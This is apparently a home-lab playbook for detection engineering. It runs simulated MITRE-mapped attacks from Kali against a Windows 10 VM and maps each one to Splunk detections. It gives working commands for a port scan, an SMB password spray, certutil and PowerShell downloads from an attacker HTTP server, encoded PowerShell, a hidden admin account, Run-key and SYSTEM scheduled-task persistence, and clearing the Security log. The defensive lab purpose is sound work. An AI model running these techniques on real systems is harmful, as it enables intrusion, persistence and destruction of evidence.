# Attack playbook

All attacks ran inside the isolated VMnet2 network (192.168.50.0/24).
- **Attacker:** Kali 192.168.50.20
- **Victim:** WIN10-VICTIM 192.168.50.10
- **SIEM:** Splunk on host 192.168.50.1

No real malware was used. Payloads were a harmless text file or a path to a file that does not exist.
Attacks 3–8 assume the attacker already has a foothold on the victim (post-compromise simulation).

> ⚠️ Only run these against systems you own, in an isolated lab.

---

## 1. Port scan (T1046) → DET-001
**Kali**
```bash
sudo nmap -sS -Pn -n -p 1-1000 192.168.50.10
```
- `-n` skips DNS resolution. Without it, this nmap build crashed (the lab has no DNS server).
- Result: all 1,000 ports *filtered*. Nmap still learned the host is up (ARP) and is a VMware VM (MAC vendor).

---

## 2. SMB brute force (T1110) → DET-002
**Victim (Admin PowerShell)**: temporarily allow SMB from Kali only
```powershell
New-NetFirewallRule -DisplayName "SOC-Lab: SMB 445 from Kali (attack sim)" -Direction Inbound -Protocol TCP -LocalPort 445 -RemoteAddress 192.168.50.20 -Action Allow
```
**Kali**
```bash
printf "123456\npassword\nPassword1\nqwerty\nletmein\nWelcome1\nadmin\nadmin123\nSummer2026\nWinter2026\niloveyou\nabc123\nPassw0rd\nsocadmin\nchangeme\n" > ~/passwords.txt
nxc smb 192.168.50.10 -u socadmin -p ~/passwords.txt
```
Result: attempts 1–10 `STATUS_LOGON_FAILURE`, 11–15 `STATUS_ACCOUNT_LOCKED_OUT`.

**Cleanup**
```powershell
Remove-NetFirewallRule -DisplayName "SOC-Lab: SMB 445 from Kali (attack sim)"
```
```bash
rm ~/passwords.txt
```

---

## 3. Tool download with built-in programs (T1105) → DET-003, DET-004
**Kali**: host a harmless file
```bash
mkdir -p ~/www && cd ~/www
echo "SOC-Lab benign test file - not malware" > payload.txt
python3 -m http.server 8080
```
**3a. certutil (victim)**
```powershell
certutil.exe -urlcache -split -f http://192.168.50.20:8080/payload.txt C:\Users\Public\payload.txt
```
Result: **blocked by Microsoft Defender** (`Trojan:Win32/Ceprolad.A`): *"Access is denied"*.

**3b. PowerShell (victim)**
```powershell
powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri http://192.168.50.20:8080/payload.txt -OutFile C:\Users\Public\payload.txt"
```
Result: **succeeded**; Sysmon 1 → 11 → 3 linked by one ProcessGuid.

**Cleanup**: stop the server (Ctrl + C) and:
```powershell
Remove-Item C:\Users\Public\payload.txt
```

---

## 4. Encoded PowerShell (T1059.001, T1027) → DET-005
**Victim**
```powershell
$cmd = 'Write-Output "SOC-Lab encoded test"; whoami; hostname'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell.exe -NoProfile -EncodedCommand $enc
```

---

## 5–7. Persistence → DET-006, DET-007, DET-008
**Victim (Admin PowerShell)**
```powershell
# 5. Backdoor admin account (T1136.001, T1098)
$pw = Read-Host -AsSecureString "Throwaway password for svc_update"
New-LocalUser -Name "svc_update" -Password $pw -Description "Windows Update Service"
Add-LocalGroupMember -Group "Administrators" -Member "svc_update"

# 6. Registry Run key (T1547.001)
New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdateHelper" -Value "C:\Users\Public\updater.exe" -PropertyType String -Force

# 7. Scheduled task as SYSTEM (T1053.005)
schtasks /create /tn "WindowsUpdateCheck" /tr "C:\Users\Public\updater.exe" /sc daily /st 09:00 /ru SYSTEM /f
```
**Cleanup** (also logged: 4733, 4726, 4699)
```powershell
Remove-LocalGroupMember -Group "Administrators" -Member "svc_update"
Remove-LocalUser -Name "svc_update"
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsUpdateHelper"
schtasks /delete /tn "WindowsUpdateCheck" /f
Get-LocalUser | Where-Object Enabled | Select-Object Name   # baseline: only socadmin
```

---

## 8. Clear the Security log (T1070.001) → DET-009
**Victim (Admin PowerShell)**
```powershell
wevtutil cl Security
Get-WinEvent -LogName Security -MaxEvents 5 | Select-Object TimeCreated, Id
```
Result: only event **1102** remains on the victim. All earlier evidence remains in Splunk.
